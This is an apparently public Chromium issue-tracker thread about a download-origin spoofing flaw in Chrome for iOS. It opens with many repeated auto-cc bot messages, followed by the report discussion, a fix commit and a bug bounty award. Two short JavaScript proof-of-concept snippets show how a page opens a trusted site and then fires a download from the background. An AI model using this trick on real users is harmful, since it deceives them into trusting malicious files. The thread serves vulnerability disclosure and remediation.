You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-18)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-19)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### ar...@chromium.org (2024-08-26)

> This reproduces on desktop Chrome as well (tested on macOS),

Since it reproduce on every OSes, I added them all, and updated the title. There is a similar issue I would like to dedup into this.

### ar...@chromium.org (2024-08-26)

Simple reproducer: Open a popup, then triggers a download.

```
  var w = window.open("https://www.google.com/");
  setTimeout(function(){
    location = "safe.php";
  }, 3000);

```

From [bug 362018428](https://issues.chromium.org/issues/362018428)

### ar...@chromium.org (2024-08-26)

[qinmin@chromium.org](mailto:qinmin@chromium.org): I don't see [ajuma@google.com](mailto:ajuma@google.com) to resolve this bug after two years.
Since we have the same issues on non-iOS, 4 duplicate at the moment, should I assign this to you? Do you think this is something we want to address?

### pr...@gmail.com (2024-08-26)

This report is for iOS only and that's because that issues for non-iOS, we could actually check the origin of the downloaded file with a few different ways, while there is no way to check the origin when we reproduce this on iOS Chrome, which means this issue becomes bad enough like this high sev issue:  https://issues.chromium.org/issues/40055527

### ar...@chromium.org (2024-08-26)

> for non-iOS, we could actually check the origin of the downloaded file

I will let [qinmin@chromium.org](mailto:qinmin@chromium.org) decides if this bug should be duplicated per platform or consolidated.

Note that on Linux, we don't really display the "source" either. (See screenshot)
So, this seems equivalent to me.

We may say "hovering the link icon" will display the source, but this is a bit far fetched. No user would reasonably open `chrome://download` and discover this by themselves.

### aj...@google.com (2024-08-26)

UI is built separately for iOS and for other platforms, so IMO the bugs should not be merged (and I'm definitely not the right owner for non-iOS UI).

### pr...@gmail.com (2024-08-27)

>Simple reproducer: Open a popup, then triggers a download.

  var w = window.open("https://www.google.com/");
  setTimeout(function(){
    location = "safe.php";
  }, 3000);
From bug 362018428

As you noted, this requires to allow a popup which is not really reliable.

This is the PoC demo that works without allowing a popup like that similar high severity issue I mentioned [https://issues.chromium.org/issues/40055527]

https://pwning.geniuscoolcat.com/iOS_Chrome_downspoof.php

PoC demo video: https://geniuscoolcat.com/RPReplay_Final1724731152.mp4

```
<script>
function a(){
	window.open('https://www.google.com/chrome/', 'x');
	setTimeout(function(){
		window.open('/downspoofer.php', 'x');
	}, 3000);
}
</script> 
<center><input type="button" class="button" value="Click here!" onclick="a()"></center>
```



### pr...@gmail.com (2024-08-27)

>Note that on Linux, we don't really display the "source" either. (See screenshot) So, this seems equivalent to me.

We may say "hovering the link icon" will display the source, but this is a bit far fetched. No user would reasonably open chrome://download and discover this by themselves.

I believe that's actually important security mitigation factor, since we can't check chrome://download from iOS Chrome unlike other OS and it's not really an issue if users could check the origin if they want to, even if that is "hovering the link icon" as one way to reveal it, since Mac OS and Linux users are likely very used to that situation where you need to hover the icon to check the extension and/or origin and so on.

### aj...@google.com (2024-11-18)

Passing to download manager owners.

### ol...@google.com (2024-11-19)

We could prevent starting a download from backgrounded tabs. Would this break any valid workflow?



### aj...@google.com (2024-11-19)

The only one I can think of is a user clicks on something to start a download (e.g., something that involves doing server-side work first so is slow to start), then switches tabs while they wait, and then nothing happens.

I don't know how common this would be though. So it might be worth trying to do with a kill-switch, or we could start by adding metrics to see how common background-tab downloads are.

### ol...@google.com (2024-11-20)

Another option would be to somehow add the triggering domain to the download bar. 

### ol...@google.com (2024-11-21)

Actually, blocking the download seems harder than just blocking the request.
The malicious tab is opening a foreground tab (that it now owns) and in that tabs, triggers a download navigation.
This seems that this is used in many situations (opening a download in a new tab), so just blocking it may not be an option.

In this situation, there are 3 domains involved
- the background tab one (initiating the download)
- the foreground tab one (visible)
- the download file one (hosting the download file)

We could block the download or display the domain in the bar for some combinations of domain like (visible.domain != about:blank and visible.domain != initiating.domain).

If we want to display the domain, we also need to know if the interesting domain is the initiating one or the downloaded one.


A very simple fix would be to add the downloaded file domain on the bar. This would mimic what we have on desktop, but probably not the safest (you could host your file on a legitimate domain)

### ol...@google.com (2024-11-21)

@arthursonzogni: any advice on the correct path forward?

### ar...@chromium.org (2024-11-27)

> @arthursonzogni: any advice on the correct path forward?

I've never personally used an iPhone or Chrome for iOS, so it is hard for me to talk about it.
If this interaction allows a website to bypass an pre-existing security feature, it would indeed be a valuable thing to fix. As it stands, it seems more like a request to implement a new, potentially useful, feature.

Trying to block downloads based solely on heuristics (initiated from background tab, about::blank) is likely to create more problems than it solves. We could end up breaking legitimate websites, and vulnerability reporter will inevitably try to explore what lies on the frontier of the heuristics. It risks becoming an endless game of cat and mouse if we accept: "users might be tricked into thinking the download was initiated by someone else, we must block this pattern".

Providing additional information like the origin initiating the download (or the top-document's origin) might be worth for some users, but I suspect most users won't really check it. Especially if it is hidden inside a `chrome://downloads` page.

So TLDR: I don't know what you might want to do. Ideally the Download OWNERS would have an opinion about what would be valuable.

### pr...@gmail.com (2024-11-30)

Hi, thanks for the elaboration, I just wanted to let you know and emphasize that iOS Chrome does NOT have a chrome://downloads page in the first place anyways, iOS Chrome is allowing to spoof the origin of downloaded file as if it's from any trusted legitimate site, which is bad.

Please refer to #comment467 with a demo video and #comment468 with the image of no chrome://downloads page for iOS Chrome.

### ol...@google.com (2024-11-30)

Yes, we got that.
We don't have a download manager on iOS because it does not really make sense due to sandbox issues.
We lose access to the file after the download.
On iOS, I think we will have to add a "from... domain in the bottom bar". I think this is the best we can do.
I *think* the API provides enough data to do that, otherwise I will file a bug to Webkit/Apple.

To be honest, I think the desktop workaround is buggy,.
Sometimes it shows a "From <triggering domain>" in the download manager, but not in the scenario of the POC (131.0.6778.86). So I don't think it helps at all in this scenario.



### ap...@google.com (2024-12-04)

Project: chromium/src  

Branch: main  

Author: Olivier ROBIN <[olivierrobin@google.com](mailto:olivierrobin@google.com)>  

Link:      <https://chromium-review.googlesource.com/6062881>

Add originating host to download bar if it is not the omnibox one

---


Expand for full commit details
```
Add originating host to download bar if it is not the omnibox one 
 
It is possible for a tab to trigger a download in another tab. 
This can lead to confusing the user by showing them a legitimate 
page, with its URL in omnibox, but trigger an evil download 
from the background. 
 
iOS18.2 introduces a property in WKDownload that contains the 
source host (the host of the frame that triggered the download). 
Put that information in the download bar if it is different from 
the host currently in the omnibox. 
 
Bug: 40061023 
Change-Id: Idbc65465615ddf1ced84d3cb972d57b40a1b0b37 
Reviewed-on: https://chromium-review.googlesource.com/c/chromium/src/+/6062881 
Reviewed-by: Quentin Pubert <qpubert@google.com> 
Commit-Queue: Olivier Robin <olivierrobin@chromium.org> 
Cr-Commit-Position: refs/heads/main@{#1391621}

```

---

Files:

- M `ios/chrome/app/strings/ios_strings.grd`
- A `ios/chrome/app/strings/ios_strings_grd/IDS_IOS_DOWNLOAD_MANAGER_ORIGIN_HOST_LABEL.png.sha1`
- M `ios/chrome/browser/download/ui_bundled/download_manager_consumer.h`
- M `ios/chrome/browser/download/ui_bundled/download_manager_mediator.mm`
- M `ios/chrome/browser/download/ui_bundled/download_manager_view_controller.mm`
- M `ios/chrome/test/fakes/fake_download_manager_consumer.mm`
- M `ios/web/download/download_controller_impl.h`
- M `ios/web/download/download_controller_impl.mm`
- M `ios/web/download/download_controller_impl_unittest.mm`
- M `ios/web/download/download_native_task_impl.h`
- M `ios/web/download/download_native_task_impl.mm`
- M `ios/web/download/download_native_task_impl_unittest.mm`
- M `ios/web/download/download_task_impl.h`
- M `ios/web/download/download_task_impl.mm`
- M `ios/web/download/download_task_impl_unittest.mm`
- M `ios/web/download/web_state_content_download_task.h`
- M `ios/web/download/web_state_content_download_task.mm`
- M `ios/web/download/web_state_content_download_task_unittest.mm`
- M `ios/web/navigation/crw_wk_navigation_handler.mm`
- M `ios/web/public/download/download_controller.h`
- M `ios/web/public/download/download_task.h`
- M `ios/web/public/test/fakes/fake_download_task.h`
- M `ios/web/public/test/fakes/fake_download_task.mm`

---

Hash: 31023585b5b2df689f5045dd0afd148eabbcb606  

Date:  Wed Dec 04 13:54:02 2024


---

### ol...@google.com (2024-12-04)

This is a fix that will add the triggering domain to the download bar if it is different form the domain in the omnibox.
It will be in M133 and require iOS18.2 as it was far simpler to use the new API https://developer.apple.com/documentation/webkit/wkdownload/originatingframe?language=objc

As the bug is 2 years old and Desktop and Android do not handle this correctly either, I don't think it is critical to rush a temporary solution on earlier versions.


### sp...@google.com (2024-12-05)

** NOTE: This is an automatically generated email **

Hello,

Congratulations! The Chrome Vulnerability Rewards Program (VRP) Panel has decided to award you $1000.00 for this report.

Rationale for this decision:
report of a feature request that resulted in a security beneficial change 


Important: If you aren't already registered with Google as a supplier, p2p-vrp@google.com will reach out to you. If you have registered in the past, no need to repeat the process – you can sit back and relax, and we will process the payment soon.

If you have any payment related requests, please direct them to p2p-vrp@google.com. Please remember to include the subject of this email and the email address that the report was sent from.


Thank you for your efforts and helping us make Chrome more secure for all users!

Cheers,
Chrome VRP Panel Bot


P.S. One other thing we'd like to mention:

* Please do NOT publicly disclose details until a fix has been released to all our users. Early public disclosure may cancel the provisional reward. Also, please be considerate about disclosure when the bug affects a core library that may be used by other products. Please do NOT share this information with third parties who are not directly involved in fixing the bug. Doing so may cancel the provisional reward. Please be honest if you have already disclosed anything publicly or to third parties. Lastly, we understand that some of you are not interested in money. We offer the option to donate your reward to an eligible charity. If you prefer this option, let us know and we will also match your donation - subject to our discretion. Any rewards that are unclaimed after 12 months will be donated to a charity of our choosing.
Please contact security-vrp@chromium.org with any questions.

### am...@chromium.org (2024-12-05)

Thank you for your report that resulted in this security beneficial change to Chrome.

### ol...@google.com (2025-02-05)

Correction to post 479:
as the fix requires iOS18.2 and M133 branch is compiled with iOS18.1 SDK, the fix will only be in 134.

### pr...@gmail.com (2025-02-05)

Thanks for the confirmation. After looking back this report again, I believe this should've been considered from only iOS Chrome perspective for assessment since that clearly raises the bar that makes this issue S2 moderate.

### ch...@google.com (2025-03-13)

This bug has been closed for more than 14 weeks. Removing issue access restrictions.

---
*Data from [Chromium Issue Tracker](https://issues.chromium.org/issues/40061023)*
